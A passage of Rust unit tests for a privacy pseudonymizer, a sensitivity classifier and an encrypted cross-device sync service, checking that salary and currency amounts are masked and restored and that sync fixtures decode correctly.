        let raw_zh = "我的月薪 35000-45000，年薪：50万，资产 120万，日薪 2000，奖金 50000";
        let masked_zh = ReversiblePseudonymizer::pseudonymize(raw_zh, &mut map);
        for leaked in ["35000", "45000", "50万", "120万", "2000", "50000"] {
            assert!(
                !masked_zh.contains(leaked),
                "Expected '{leaked}' to be masked, got: {masked_zh}"
            );
        }
        assert!(masked_zh.contains("[AMOUNT_"));
        assert_eq!(map.restore(&masked_zh), raw_zh);

        // Word-boundary check on [kKmMwW]\b: must NOT eat leading letter of "monthly"/"weekly"!
        let mut map_wb = PseudonymMap::default();
        let masked_wb = ReversiblePseudonymizer::pseudonymize(
            "budget 3000 monthly and salary 5000 weekly",
            &mut map_wb,
        );
        assert!(!masked_wb.contains("3000"));
        assert!(!masked_wb.contains("5000"));
        assert!(
            masked_wb.contains(" monthly") && masked_wb.contains(" weekly"),
            "Unit suffix must enforce word boundary, got: {masked_wb}"
        );
        assert_eq!(
            map_wb.restore(&masked_wb),
            "budget 3000 monthly and salary 5000 weekly"
        );

        // Ranges + net worth + loan + k suffix
        let mut map_en = PseudonymMap::default();
        let raw_en = "My salary is 120k-150k, budget around 3000, net worth 800000, loan 50000";
        let masked_en = ReversiblePseudonymizer::pseudonymize(raw_en, &mut map_en);
        for leaked in ["120k", "150k", "3000", "800000", "50000"] {
            assert!(
                !masked_en.contains(leaked),
                "Expected '{leaked}' to be masked, got: {masked_en}"
            );
        }
        assert_eq!(map_en.restore(&masked_en), raw_en);

        // Mixed unit + unit-less range tail ("月薪 35000元 到 45000") + 银行账户 must mask BOTH values!
        let mut map_mix = PseudonymMap::default();
        let raw_mix = "月薪 35000元 到 45000，银行账户 6222021234";
        let masked_mix = ReversiblePseudonymizer::pseudonymize(raw_mix, &mut map_mix);
        for leaked in ["35000", "45000", "6222021234"] {
            assert!(
                !masked_mix.contains(leaked),
                "Expected '{leaked}' to be masked, got: {masked_mix}"
            );
        }
        assert_eq!(map_mix.restore(&masked_mix), raw_mix);

        // L2 classifier parity for extended finance, budget, and currency keywords
        for sample in [
            "日薪 2000",
            "奖金 50000",
            "股票持仓 30万",
            "预算 3000",
            "monthly budget is 3000",
            "budget is 3000",
            "budget around $3000",
            "spent $5000 on gear",
            "My wages are 4000",
            "loan 50000",
        ] {
            assert_eq!(
                PrivacySensitivityClassifier::classify(sample, "").tier,
                MemorySensitivityTier::L2SensitivePrivate,
                "Expected L2 classification for '{sample}'"
            );
        }

        // P0-02 derive_safe_thread_title: collapses ALL L2 (including non-PII health/medical) & L3!
        assert_eq!(
            derive_safe_thread_title("我叫林晓明，月薪 35000，讨论下月预算"),
            "Private Conversation"
        );
        assert_eq!(
            derive_safe_thread_title("我对花生严重过敏并有重度抑郁"),
            "Private Conversation"
        );
        assert_eq!(
            derive_safe_thread_title("my api key is sk-proj-supersecret1234567890"),
            "Private Conversation"
        );
        assert_eq!(
            derive_safe_thread_title("Review Rust workspace build times"),
            "Review Rust workspace build times"
        );
    }

    #[test]
    fn v811_interop_decodes_real_csharp_golden_fixtures_plain_and_e2ee_asserting_every_field() {
        const CSHARP_PLAIN: &str =
            include_str!("../../../../tests/fixtures/sync-interop/csharp_writer_plain_v2.jsonl");
        const CSHARP_E2EE: &str =
            include_str!("../../../../tests/fixtures/sync-interop/csharp_writer_e2ee_v2.jsonl");
        const PASS: &str = "aemeath-interop-fixture-2026";

        // 1. Decode real C# plain Wire v2 fixture with real Rust CrossDeviceSyncService reader
        let plain_dir = tempdir().unwrap();
        let plain_devices = plain_dir.path().join("devices");
        std::fs::create_dir_all(&plain_devices).unwrap();
        std::fs::write(
            plain_devices.join("csharp-fixture-plain.jsonl"),
            CSHARP_PLAIN,
        )
        .unwrap();

        let mgr_plain = make_manager();
        let sync_plain = CrossDeviceSyncService::new(mgr_plain.clone());
        let rep_plain = sync_plain
            .sync_now(plain_dir.path(), "rust-reader-plain", None)
            .unwrap();
        assert_eq!(rep_plain.rejected_invalid_envelopes, 0);
        assert_eq!(rep_plain.rejected_unencrypted_l2, 0);
        assert_eq!(rep_plain.imported_memories, 3);
        assert_eq!(rep_plain.imported_tombstones, 1);
        assert_eq!(rep_plain.imported_reminders, 1);
        assert_eq!(rep_plain.imported_threads, 0);
        assert_eq!(rep_plain.imported_messages, 0);
        assert_eq!(
            mgr_plain
                .db()
                .get_sync_peer_cursor("csharp-fixture-plain")
                .unwrap(),
            1
        );

        let act = mgr_plain
            .db()
            .get_memory_by_id("cs-mem-active-1")
            .unwrap()
            .expect("Expected cs-mem-active-1");
        assert_eq!(act.status, "active");
        assert_eq!(act.category, "fact");
        assert_eq!(act.memory_type, "semantic");
        assert_eq!(act.memory_key, "project_runtime");
        assert_eq!(act.content, "Project targets .NET 8 and SQLite WAL mode");
        assert_eq!(act.sensitivity_tier, "L0");
        assert_eq!(act.revision, 2);
        assert_eq!(act.superseded_by_id, "");
        assert_eq!(act.created_at_utc, "2026-12-01T09:30:00Z");
        assert_eq!(act.valid_from_utc, "2026-12-01T09:30:00Z");
        assert_eq!(act.updated_at_utc, "2026-12-02T14:15:00Z");
        assert!(act.scope_tags.contains("\"work\""));

        let sup = mgr_plain
            .db()
            .get_memory_by_id("cs-mem-superseded-1")
            .unwrap()
            .expect("Expected cs-mem-superseded-1");
        assert_eq!(sup.status, "superseded");
        assert_eq!(sup.superseded_by_id, "cs-mem-active-1");
        assert_eq!(sup.content, "Project targets .NET 6");
        assert_eq!(sup.created_at_utc, "2026-11-01T08:00:00Z");
        assert_eq!(sup.valid_from_utc, "2026-11-01T08:00:00Z");
        assert_eq!(sup.valid_until_utc.as_deref(), Some("2026-12-01T09:30:00Z"));
        assert_eq!(
            sup.invalidated_at_utc.as_deref(),
            Some("2026-12-01T09:30:00Z")
        );
        assert_eq!(sup.updated_at_utc, "2026-12-02T14:15:00Z");

        let arch = mgr_plain
            .db()
            .get_memory_by_id("cs-mem-archived-1")
            .unwrap()
            .expect("Expected cs-mem-archived-1");
        assert_eq!(arch.status, "archived");
        assert_eq!(arch.content, "Archived CI pipeline note from V7 release");
        assert_eq!(arch.sensitivity_tier, "L0");
        assert_eq!(arch.created_at_utc, "2026-11-01T08:00:00Z");
        assert_eq!(arch.valid_from_utc, "2026-11-01T08:00:00Z");
        assert_eq!(arch.updated_at_utc, "2026-12-02T14:15:00Z");

        let tomb = mgr_plain
            .db()
            .get_memory_by_id("cs-mem-tombstone-1")
            .unwrap()
            .expect("Expected cs-mem-tombstone-1");
        assert_eq!(tomb.status, "forgotten");
        assert!(tomb.prevent_relearn);
        assert!(tomb.content.is_empty());
        assert!(tomb.memory_key.is_empty());
        assert!(tomb.scene_key.is_empty());
        assert_eq!(tomb.scope_tags, "[]");
        assert!(tomb.superseded_by_id.is_empty());
        assert!(!tomb.content_hash.is_empty());

        let rems = mgr_plain.db().list_reminders(true).unwrap();
        assert_eq!(rems.len(), 1);
        assert_eq!(rems[0].id, "cs-rem-1");
        assert_eq!(rems[0].title, "Review V8.1.1 release checklist");
        assert_eq!(rems[0].notes, "Verify cross-edition sync fixtures");
        assert_eq!(rems[0].due_at_utc, "2026-12-10T10:00:00Z");
        assert_eq!(rems[0].status, "pending");
        assert!(mgr_plain.db().list_threads().unwrap().is_empty());

        // 2. Decode real C# E2EE Wire v2 fixture (PBKDF2 100k + AES-256-GCM + Header AAD)
        let e2ee_dir = tempdir().unwrap();
        let e2ee_devices = e2ee_dir.path().join("devices");
        std::fs::create_dir_all(&e2ee_devices).unwrap();
        std::fs::write(e2ee_devices.join("csharp-fixture-e2ee.jsonl"), CSHARP_E2EE).unwrap();

        let mgr_e2ee = make_manager();
        let sync_e2ee = CrossDeviceSyncService::new(mgr_e2ee.clone());
        let rep_e2ee = sync_e2ee
            .sync_now(e2ee_dir.path(), "rust-reader-e2ee", Some(PASS))
            .unwrap();
        assert_eq!(rep_e2ee.rejected_invalid_envelopes, 0);
        assert_eq!(rep_e2ee.rejected_unencrypted_envelopes, 0);
        assert_eq!(rep_e2ee.rejected_replayed_envelopes, 0);
        assert_eq!(rep_e2ee.imported_memories, 3);
        assert_eq!(rep_e2ee.imported_tombstones, 1);
        assert_eq!(rep_e2ee.imported_reminders, 1);
        assert_eq!(rep_e2ee.imported_threads, 1);
        assert_eq!(rep_e2ee.imported_messages, 2);
        assert_eq!(
            mgr_e2ee
                .db()
                .get_sync_peer_cursor("csharp-fixture-e2ee")
                .unwrap(),
            1
        );

        let sup_e = mgr_e2ee
            .db()
            .get_memory_by_id("cs-mem-superseded-1")
            .unwrap()
            .unwrap();
        assert_eq!(sup_e.superseded_by_id, "cs-mem-active-1");
        assert_eq!(sup_e.created_at_utc, "2026-11-01T08:00:00Z");
        assert_eq!(sup_e.valid_from_utc, "2026-11-01T08:00:00Z");

        let arch_e = mgr_e2ee
            .db()
            .get_memory_by_id("cs-mem-archived-1")
            .unwrap()
            .expect("Expected cs-mem-archived-1 in E2EE fixture");
        assert_eq!(arch_e.status, "archived");
        assert_eq!(arch_e.content, "Archived CI pipeline note from V7 release");
        assert_eq!(arch_e.created_at_utc, "2026-11-01T08:00:00Z");
        assert_eq!(arch_e.valid_from_utc, "2026-11-01T08:00:00Z");

        // Threads + messages decoded cleanly, incognito thread + toggled-off incognito msg absent!
        assert!(mgr_e2ee
            .db()
            .get_thread("cs-thread-incog-1")
            .unwrap()
            .is_none());
        let th = mgr_e2ee
            .db()
            .get_thread("cs-thread-1")
            .unwrap()
            .expect("Expected cs-thread-1");
        assert!(!th.is_incognito);
        assert!(!th.title.is_empty());
        let msgs = mgr_e2ee.db().list_messages("cs-thread-1").unwrap();
        assert_eq!(msgs.len(), 2);
        assert!(msgs.iter().any(|m| m.id == "cs-msg-1" && !m.is_incognito));
        assert!(msgs.iter().any(|m| m.id == "cs-msg-2" && !m.is_incognito));
        assert!(msgs.iter().all(|m| m.id != "cs-msg-incog-toggled"));

        // Replay blocked by cursor
        let rep_replay = sync_e2ee
            .sync_now(e2ee_dir.path(), "rust-reader-e2ee", Some(PASS))
            .unwrap();
        assert_eq!(rep_replay.rejected_replayed_envelopes, 1);
        assert_eq!(rep_replay.imported_memories, 0);
        assert_eq!(rep_replay.imported_messages, 0);

        // Reset cursor -> idempotent re-import produces 0 new rows across all entity types!
        mgr_e2ee
            .db()
            .with_write_conn(|c| {
                c.execute(
                    "DELETE FROM sync_peer_cursors WHERE device_id = 'csharp-fixture-e2ee'",
                    [],
                )?;
                Ok(())
            })
            .unwrap();
        let rep_idem = sync_e2ee
            .sync_now(e2ee_dir.path(), "rust-reader-e2ee", Some(PASS))
            .unwrap();
        assert_eq!(rep_idem.imported_memories, 0);
        assert_eq!(rep_idem.imported_tombstones, 0);
        assert_eq!(rep_idem.imported_reminders, 0);
        assert_eq!(rep_idem.imported_threads, 0);
        assert_eq!(rep_idem.imported_messages, 0);
    }

    #[test]
    fn v811_interop_decodes_real_rust_golden_fixtures_plain_and_e2ee() {
        const RUST_PLAIN: &str =
            include_str!("../../../../tests/fixtures/sync-interop/rust_writer_plain_v2.jsonl");
        const RUST_E2EE: &str =
            include_str!("../../../../tests/fixtures/sync-interop/rust_writer_e2ee_v2.jsonl");
        const PASS: &str = "aemeath-interop-fixture-2026";

        let plain_dir = tempdir().unwrap();
        std::fs::create_dir_all(plain_dir.path().join("devices")).unwrap();
        std::fs::write(
            plain_dir
                .path()
                .join("devices")
                .join("rust-fixture-plain.jsonl"),
            RUST_PLAIN,
        )
        .unwrap();
        let mgr_p = make_manager();
        let rep_p = CrossDeviceSyncService::new(mgr_p.clone())
            .sync_now(plain_dir.path(), "rust-self-plain", None)
            .unwrap();
        assert_eq!(rep_p.imported_memories, 3);
        assert_eq!(rep_p.imported_tombstones, 1);
        assert_eq!(rep_p.imported_reminders, 1);
        assert_eq!(rep_p.imported_threads, 0);
        assert_eq!(rep_p.imported_messages, 0);
        let arch_p = mgr_p
            .db()
            .get_memory_by_id("rust-mem-archived-1")
            .unwrap()
            .expect("Expected rust-mem-archived-1 in plain fixture");
        assert_eq!(arch_p.status, "archived");
        assert_eq!(
            arch_p.content,
            "Legacy milestone checklist archived after v7 release"
        );
        assert_eq!(arch_p.created_at_utc, "2026-10-01T08:00:00Z");
        assert_eq!(arch_p.valid_from_utc, "2026-10-01T08:00:00Z");
        assert_eq!(arch_p.updated_at_utc, "2026-11-15T12:00:00Z");

        let e2ee_dir = tempdir().unwrap();
        std::fs::create_dir_all(e2ee_dir.path().join("devices")).unwrap();
        std::fs::write(
            e2ee_dir
                .path()
                .join("devices")
                .join("rust-fixture-e2ee.jsonl"),
            RUST_E2EE,
        )
        .unwrap();
        let mgr_e = make_manager();
        let rep_e = CrossDeviceSyncService::new(mgr_e.clone())
            .sync_now(e2ee_dir.path(), "rust-self-e2ee", Some(PASS))
            .unwrap();
        assert_eq!(rep_e.imported_memories, 3);
        assert_eq!(rep_e.imported_tombstones, 1);
        assert_eq!(rep_e.imported_reminders, 1);
        assert_eq!(rep_e.imported_threads, 1);
        assert_eq!(rep_e.imported_messages, 2);
        assert_eq!(
            mgr_e
                .db()
                .get_memory_by_id("rust-mem-superseded-1")
                .unwrap()
                .unwrap()
                .superseded_by_id,
            "rust-mem-active-1"
        );
        assert_eq!(
            mgr_e
                .db()
                .get_memory_by_id("rust-mem-archived-1")
                .unwrap()
                .unwrap()
                .status,
            "archived"
        );
        assert!(mgr_e
            .db()
            .get_thread("rust-thread-incog-1")
            .unwrap()
            .is_none());
        let msgs = mgr_e.db().list_messages("rust-thread-1").unwrap();
        assert_eq!(msgs.len(), 2);
        assert!(msgs.iter().all(|m| m.id != "rust-msg-incog-toggled"));
    }

    #[test]
    fn v811_p1_01_e2ee_passphrase_preserves_leading_trailing_whitespace() {
        let dir = tempdir().unwrap();
        let pass_with_spaces = "  spaced-pass-2026  ";
        let mgr_a = make_manager();
        mgr_a
            .add_or_evolve_memory(
                "Team runs spaced-passphrase PBKDF2 parity",
                "work",
                "semantic",
                "",
                None,
                "user",
                0.9,
                0.8,
            )
            .unwrap();
        CrossDeviceSyncService::new(mgr_a)
            .sync_now(dir.path(), "dev-ws-a", Some(pass_with_spaces))
            .unwrap();

        let mgr_wrong = make_manager();
        let rep_wrong = CrossDeviceSyncService::new(mgr_wrong)
            .sync_now(dir.path(), "dev-ws-wrong", Some(pass_with_spaces.trim()))
            .unwrap();
        assert_eq!(rep_wrong.rejected_invalid_envelopes, 1);
        assert_eq!(rep_wrong.imported_memories, 0);
        let _ = std::fs::remove_file(dir.path().join("devices").join("dev-ws-wrong.jsonl"));

        let mgr_ok = make_manager();
        let rep_ok = CrossDeviceSyncService::new(mgr_ok)
            .sync_now(dir.path(), "dev-ws-ok", Some(pass_with_spaces))
            .unwrap();
        assert_eq!(rep_ok.rejected_invalid_envelopes, 0);
        assert_eq!(rep_ok.imported_memories, 1);
    }

    #[test]
    fn v811_p1_04_sync_same_revision_update_bumps_revision_purges_vectors_and_guards_enqueue() {
        let dir = tempdir().unwrap();
        let devices = dir.path().join("devices");
        std::fs::create_dir_all(&devices).unwrap();

        let mgr = make_manager();
        let db = mgr.db();
        let local_item = CanonicalMemoryItem {
            id: "sync-rev-race".into(),
            category: "work".into(),
            memory_key: "build.tool".into(),
            content: "Original rev2 content".into(),
            sensitivity_tier: "L0".into(),
            scope_tags: r#"["work"]"#.into(),
            status: "active".into(),
            revision: 2,
            content_hash: aemeath_core::compute_normalized_content_hash("Original rev2 content"),
            created_at_utc: "2026-01-01T00:00:00Z".into(),
            updated_at_utc: "2026-06-01T00:00:00Z".into(),
            valid_from_utc: "2026-01-01T00:00:00Z".into(),
            ..Default::default()
        };
        db.upsert_memory_item(&local_item).unwrap();
        assert!(mgr.vectors().index_memory_sync(&local_item).unwrap());
        assert_eq!(db.count_memory_vectors().unwrap(), 1);

        let stale_vec = LocalSemanticHashEmbedder::embed(&local_item.content);
        let (stale_blob, stale_scale) = VectorMathSq8::quantize_sq8(&stale_vec);
        let stale_rec = aemeath_core::MemoryVectorRecord {
            memory_id: local_item.id.clone(),
            model: FALLBACK_MODEL_ID.to_string(),
            dimensions: stale_vec.len() as i32,
            vector_blob: stale_blob,
            quantization: "sq8".to_string(),
            scale: stale_scale,
        };

        let peer_payload = serde_json::json!({
            "memories": [{
                "id": "sync-rev-race",
                "category": "work",
                "memoryKey": "build.tool",
                "content": "Updated rev2-from-peer content",
                "sensitivityTier": "L0",
                "scopeTagsJson": "[\"work\"]",
                "status": "active",
                "revision": 2,
                "createdAtUtc": "2026-01-01T00:00:00Z",
                "updatedAtUtc": "2026-06-02T00:00:00Z",
                "validFromUtc": "2026-01-01T00:00:00Z"
            }],
            "reminders": [],
            "threads": [],
            "messages": []
        });
        let peer_env = serde_json::json!({
            "schemaVersion": 2,
            "deviceId": "peer-rev",
            "deviceName": "PeerRev",
            "exportedAtUtc": "2026-06-02T00:00:00Z",
            "seq": 1,
            "envelopeAadVersion": 1,
            "encrypted": false,
            "payloadJson": peer_payload.to_string()
        });
        std::fs::write(devices.join("peer-rev.jsonl"), format!("{peer_env}\n")).unwrap();

        let rep = CrossDeviceSyncService::new(mgr.clone())
            .sync_now(dir.path(), "local-rev", None)
            .unwrap();
        assert_eq!(rep.imported_memories, 1);

        let updated = db.get_memory_by_id("sync-rev-race").unwrap().unwrap();
        assert_eq!(updated.content, "Updated rev2-from-peer content");
        assert_eq!(
            updated.revision, 3,
            "Sync content update with same revision MUST bump local revision to max(local,remote)+1!"
        );

        assert!(!db
            .upsert_memory_vector_if_revision_matches(&stale_rec, 2, true)
            .unwrap());
        db.enqueue_vector_index_with_revision("memory", "sync-rev-race", 2)
            .unwrap();
        assert!(
            db.list_due_vector_index_jobs(10).unwrap().is_empty(),
            "Explicit stale target_revision=2 must NOT enqueue when current active revision is 3!"
        );
        db.enqueue_vector_index_with_revision("memory", "sync-rev-race", 3)
            .unwrap();
        let jobs = db.list_due_vector_index_jobs(10).unwrap();
        assert_eq!(jobs.len(), 1);
        assert_eq!(jobs[0].target_revision, 3);

        let arch_payload = serde_json::json!({
            "memories": [{
                "id": "sync-rev-race",
                "category": "work",
                "memoryKey": "build.tool",
                "content": "Updated rev2-from-peer content",
                "sensitivityTier": "L0",
                "scopeTagsJson": "[\"work\"]",
                "status": "archived",
                "revision": 3,
                "createdAtUtc": "2026-01-01T00:00:00Z",
                "updatedAtUtc": "2026-06-03T00:00:00Z",
                "validFromUtc": "2026-01-01T00:00:00Z"
            }],
            "reminders": [],
            "threads": [],
            "messages": []
        });
        let arch_env = serde_json::json!({
            "schemaVersion": 2,
            "deviceId": "peer-rev",
            "deviceName": "PeerRev",
            "exportedAtUtc": "2026-06-03T00:00:00Z",
            "seq": 2,
            "envelopeAadVersion": 1,
            "encrypted": false,
            "payloadJson": arch_payload.to_string()
        });
        std::fs::write(devices.join("peer-rev.jsonl"), format!("{arch_env}\n")).unwrap();
        CrossDeviceSyncService::new(mgr.clone())
            .sync_now(dir.path(), "local-rev", None)
            .unwrap();
        assert_eq!(
            db.get_memory_by_id("sync-rev-race")
                .unwrap()
                .unwrap()
                .status,
            "archived"
        );
        assert_eq!(
            db.count_memory_vectors().unwrap(),
            0,
            "Archiving a memory via sync MUST purge its memory_vectors in the sync transaction!"
        );
    }

    #[test]
    fn v811_p0_01_finance_classification_and_redaction_covers_verbs_currencies_and_legacy_ranges() {
        for sample in [
            "本月结余USD 3000",
            "EUR 500",
            "£250",
            "€1,200.50",
            "GBP 800",
            "JPY 50000",
            "salary was 35000",
            "wages were approx. 42000",
            "budget is around 3000",
            "预算有3000",
            "存款达50万",
        ] {
            let res = PrivacySensitivityClassifier::classify(sample, "fact");
            assert_eq!(
                res.tier,
                MemorySensitivityTier::L2SensitivePrivate,
                "Expected L2SensitivePrivate for '{sample}', got {:?} ({})",
                res.tier,
                res.reason
            );
        }

        // Must NOT false-positive on ASCII words ending with currency code substrings like "eur"
        let benign = PrivacySensitivityClassifier::classify("Amateur 500 competition", "fact");
        assert_eq!(benign.tier, MemorySensitivityTier::L0General);

        // Redaction + round-trip restoration
        for (input, forbidden, expected_preserved) in [
            ("本月结余USD 3000", "3000", "本月结余"),
            ("EUR 500 for flight", "500", "for flight"),
            ("Paid £250 and €1,200", "250", "Paid"),
            ("salary was 35000 last year", "35000", "salary was"),
            ("wages were roughly 42000", "42000", "wages were roughly"),
            ("月薪 到 45000", "45000", "月薪"),
            ("salary to 45000", "45000", "salary"),
            ("月薪大约有 35000 到 45000", "45000", "月薪"),
        ] {
            let mut map = PseudonymMap::default();
            let scrubbed = ReversiblePseudonymizer::pseudonymize(input, &mut map);
            assert!(
                !scrubbed.contains(forbidden),
                "Scrubbed '{input}' still leaked '{forbidden}': {scrubbed}"
            );
            assert!(
                scrubbed.contains(expected_preserved),
                "Scrubbed '{input}' lost preserved text '{expected_preserved}': {scrubbed}"
            );
            assert_eq!(
                map.restore(&scrubbed),
                input,
                "Option B restore mismatch for '{input}' (scrubbed='{scrubbed}')"
            );
        }
    }

    #[test]
    fn v811_p1_04_sync_metadata_only_update_never_decreases_revision() {
        let dir = tempdir().unwrap();
        let devices = dir.path().join("devices");
        std::fs::create_dir_all(&devices).unwrap();

        let mgr = make_manager();
        let db = mgr.db();
        let local_item = CanonicalMemoryItem {
            id: "sync-meta-mono".into(),
            category: "work".into(),
            memory_key: "docs.style".into(),
            content: "Team writes concise RFC documents".into(),
            sensitivity_tier: "L0".into(),
            scope_tags: r#"["work"]"#.into(),
            status: "active".into(),
            revision: 5,
            importance: 0.4,
            content_hash: aemeath_core::compute_normalized_content_hash(
                "Team writes concise RFC documents",
            ),
            created_at_utc: "2026-01-01T00:00:00Z".into(),
            updated_at_utc: "2026-06-01T00:00:00Z".into(),
            valid_from_utc: "2026-01-01T00:00:00Z".into(),
            ..Default::default()
        };
        db.upsert_memory_item(&local_item).unwrap();

        // Peer sends metadata-only update (newer updatedAtUtc, higher importance, smaller revision=2)
        let peer_payload = serde_json::json!({
            "memories": [{
                "id": "sync-meta-mono",
                "category": "work",
                "memoryKey": "docs.style",
                "content": "Team writes concise RFC documents",
                "sensitivityTier": "L0",
                "scopeTagsJson": "[\"work\"]",
                "status": "active",
                "revision": 2,
                "importance": 0.92,
                "createdAtUtc": "2026-01-01T00:00:00Z",
                "updatedAtUtc": "2026-06-02T00:00:00Z",
                "validFromUtc": "2026-01-01T00:00:00Z"
            }],
            "reminders": [],
            "threads": [],
            "messages": []
        });
        let peer_env = serde_json::json!({
            "schemaVersion": 2,
            "deviceId": "peer-meta",
            "deviceName": "PeerMeta",
            "exportedAtUtc": "2026-06-02T00:00:00Z",
            "seq": 1,
            "envelopeAadVersion": 1,
            "encrypted": false,
            "payloadJson": peer_payload.to_string()
        });
        std::fs::write(devices.join("peer-meta.jsonl"), format!("{peer_env}\n")).unwrap();

        let rep = CrossDeviceSyncService::new(mgr.clone())
            .sync_now(dir.path(), "local-meta", None)
            .unwrap();
        assert_eq!(rep.imported_memories, 1);

        let updated = db.get_memory_by_id("sync-meta-mono").unwrap().unwrap();
        assert_eq!(
            updated.revision, 5,
            "Metadata-only sync with newer timestamp and smaller remote revision must NOT decrease local revision!"
        );
        assert!((updated.importance - 0.92).abs() < 1e-6);
    }

    #[test]
    fn v811_r4_finance_plural_salaries_postfixed_euro_pound_and_currency_ranges() {
        for sample in [
            "Our salaries were approx. 42000",
            "500€",
            "200£",
            "Cost is 500 € to 700 €",
            "EUR 500 to 700",
            "500 EUR to 700",
            "$500-700",
            "¥3000～5000",
        ] {
            let res = PrivacySensitivityClassifier::classify(sample, "fact");
            assert_eq!(
                res.tier,
                MemorySensitivityTier::L2SensitivePrivate,
                "Expected L2SensitivePrivate for '{sample}', got {:?} ({})",
                res.tier,
                res.reason
            );
            assert!(
                res.scopes.iter().any(|s| s == "finance"),
                "Expected finance scope for '{sample}', got {:?}",
                res.scopes
            );
        }

        for (input, forbidden_list) in [
            ("Our salaries were approx. 42000", vec!["42000"]),
            ("EUR 500 to 700", vec!["500", "700"]),
            ("500 EUR to 700", vec!["500", "700"]),
            ("Paid 500€ and 200£", vec!["500", "200"]),
            ("Range 500€ to 700€", vec!["500", "700"]),
            (
                "Budget $500-700 and ¥3000～5000",
                vec!["500", "700", "3000", "5000"],
            ),
        ] {
            let mut map = PseudonymMap::default();
            let scrubbed = ReversiblePseudonymizer::pseudonymize(input, &mut map);
            for forbidden in forbidden_list {
                assert!(
                    !scrubbed.contains(forbidden),
                    "Scrubbed '{input}' still leaked '{forbidden}': {scrubbed}"
                );
            }
            assert_eq!(
                map.restore(&scrubbed),
                input,
                "Option B restore mismatch for '{input}' (scrubbed='{scrubbed}')"
            );
        }

        // Plaintext sync MUST re-classify & exclude mis-labeled L0 rows with plural salaries or postfixed €£
        let dir = tempdir().unwrap();
        let mgr_src = make_manager();
        let now = chrono::Utc::now().to_rfc3339();
        for (id, txt) in [
            ("mis-sal", "Our salaries were approx. 42000"),
            ("mis-eur", "Invoice total 500€"),
            ("mis-gbp", "Deposit 200£"),
        ] {
            mgr_src
                .db()
                .upsert_memory_item(&CanonicalMemoryItem {
                    id: id.into(),
                    category: "fact".into(),
                    content: txt.into(),
                    sensitivity_tier: "L0".into(),
                    status: "active".into(),
                    revision: 1,
                    content_hash: aemeath_core::compute_normalized_content_hash(txt),
                    created_at_utc: now.clone(),
                    updated_at_utc: now.clone(),
                    valid_from_utc: now.clone(),
                    ..Default::default()
                })
                .unwrap();
        }
        let rep = CrossDeviceSyncService::new(mgr_src)
            .sync_now(dir.path(), "plain-src", None)
            .unwrap();
        assert_eq!(
            rep.exported_memories, 0,
            "Plain sync MUST re-classify & exclude plural salaries and postfixed €£ rows!"
        );
    }

    #[test]
    fn v811_r5_p0_10_forget_never_cross_wipes_unrelated_encrypted_proposals_sharing_redacted_preview(
    ) {
        let mgr = make_manager();
        let db = mgr.db();
        let extractor = PreferenceExtractionService::new(mgr.clone());

        // Active encrypted L2 memory with empty memory_key and lossy redacted search_summary "[finance] 月薪"
        let active = mgr
            .add_or_evolve_memory(
                "月薪 35000",
                "finance",
                "belief",
                "",
                None,
                "user",
                0.9,
                0.85,
            )
            .unwrap()
            .unwrap();
        assert!(active.is_encrypted);

        // Two unrelated encrypted L2 pending proposals that produce the EXACT same redacted preview!
        let pid_a = extractor
            .queue_l2_proposal("月薪 50000", "finance", "belief", "")
            .unwrap();
        let pid_b = extractor
            .queue_l2_proposal("月薪 80000", "finance", "belief", "")
            .unwrap();

        let props_before = db.list_pending_proposals(true).unwrap();
        assert_eq!(props_before.len(), 2);
        assert_eq!(props_before[0].proposed_content, active.search_summary);
        assert_eq!(props_before[1].proposed_content, active.search_summary);

        // Forgetting the active memory MUST NOT reject or wipe either unrelated pending proposal!
        assert!(db.forget_memory_item(&active.id, true).unwrap());

        let props_after = db.list_pending_proposals(true).unwrap();
        assert_eq!(
            props_after.len(),
            2,
            "Unrelated encrypted pending proposals sharing a lossy summary preview MUST stay pending!"
        );
        for (pid, expected_plain) in [(&pid_a, "月薪 50000"), (&pid_b, "月薪 80000")] {
            let p = props_after.iter().find(|x| &x.id == pid).unwrap();
            assert_eq!(p.status, "pending");
            assert!(p.ciphertext_blob.is_some());
            assert_eq!(
                mgr.crypto().try_decrypt_proposal(p).as_deref(),
                Some(expected_plain)
            );
        }
    }

    #[test]
    fn v811_r5_p0_01_p0_07_p0_09_finance_plurals_empty_device_id_and_canonical_scope_filter() {
        for sample in [
            "Our bonuses were 42000",
            "Our salaries were approximately 42000",
            "Monthly budgets are nearly 5000",
            "Earnings were roughly 90000",
            "Loans are approx. 120000",
            "年终奖 50000",
            "本月结余 5000",
            "EUR 500 to 700",
        ] {
            let res = PrivacySensitivityClassifier::classify(sample, "fact");
            assert_eq!(
                res.tier,
                MemorySensitivityTier::L2SensitivePrivate,
                "Expected L2SensitivePrivate for '{sample}', got {:?} ({})",
                res.tier,
                res.reason
            );
            assert!(
                res.scopes.iter().any(|s| s == "finance"),
                "Expected finance scope for '{sample}', got {:?}",
                res.scopes
            );
            let mut map = PseudonymMap::default();
            let scrubbed = ReversiblePseudonymizer::pseudonymize(sample, &mut map);
            for num in ["42000", "5000", "90000", "120000", "50000", "500", "700"] {
                if sample.contains(num) {
                    assert!(
                        !scrubbed.contains(num),
                        "Scrubbed '{sample}' leaked '{num}': {scrubbed}"
                    );
                }
            }
            assert_eq!(map.restore(&scrubbed), sample);
        }

        // Plaintext sync re-classifies & blocks mis-labeled L0 "Our bonuses were 42000"
        let dir = tempdir().unwrap();
        let mgr_src = make_manager();
        let now = chrono::Utc::now().to_rfc3339();
        mgr_src
            .db()
            .upsert_memory_item(&CanonicalMemoryItem {
                id: "mis-bonus".into(),
                category: "fact".into(),
                content: "Our bonuses were 42000".into(),
                sensitivity_tier: "L0".into(),
                status: "active".into(),
                revision: 1,
                content_hash: aemeath_core::compute_normalized_content_hash(
                    "Our bonuses were 42000",
                ),
                created_at_utc: now.clone(),
                updated_at_utc: now.clone(),
                valid_from_utc: now.clone(),
                ..Default::default()
            })
            .unwrap();
        let rep = CrossDeviceSyncService::new(mgr_src.clone())
            .sync_now(dir.path(), "plain-bonus-src", None)
            .unwrap();
        assert_eq!(rep.exported_memories, 0);

        // P0-07: Empty/whitespace device_id rejected on export AND on peer import
        assert!(CrossDeviceSyncService::new(mgr_src.clone())
            .sync_now(dir.path(), "   ", Some("pass-r5"))
            .is_err());
        assert!(CrossDeviceSyncService::new(mgr_src)
            .sync_now(dir.path(), "", None)
            .is_err());

        let e2ee_dir = tempdir().unwrap();
        let devices = e2ee_dir.path().join("devices");
        std::fs::create_dir_all(&devices).unwrap();
        let bad_env = serde_json::json!({
            "schemaVersion": 2,
            "deviceId": "   ",
            "deviceName": "NoId",
            "exportedAtUtc": now,
            "seq": 1,
            "envelopeAadVersion": 1,
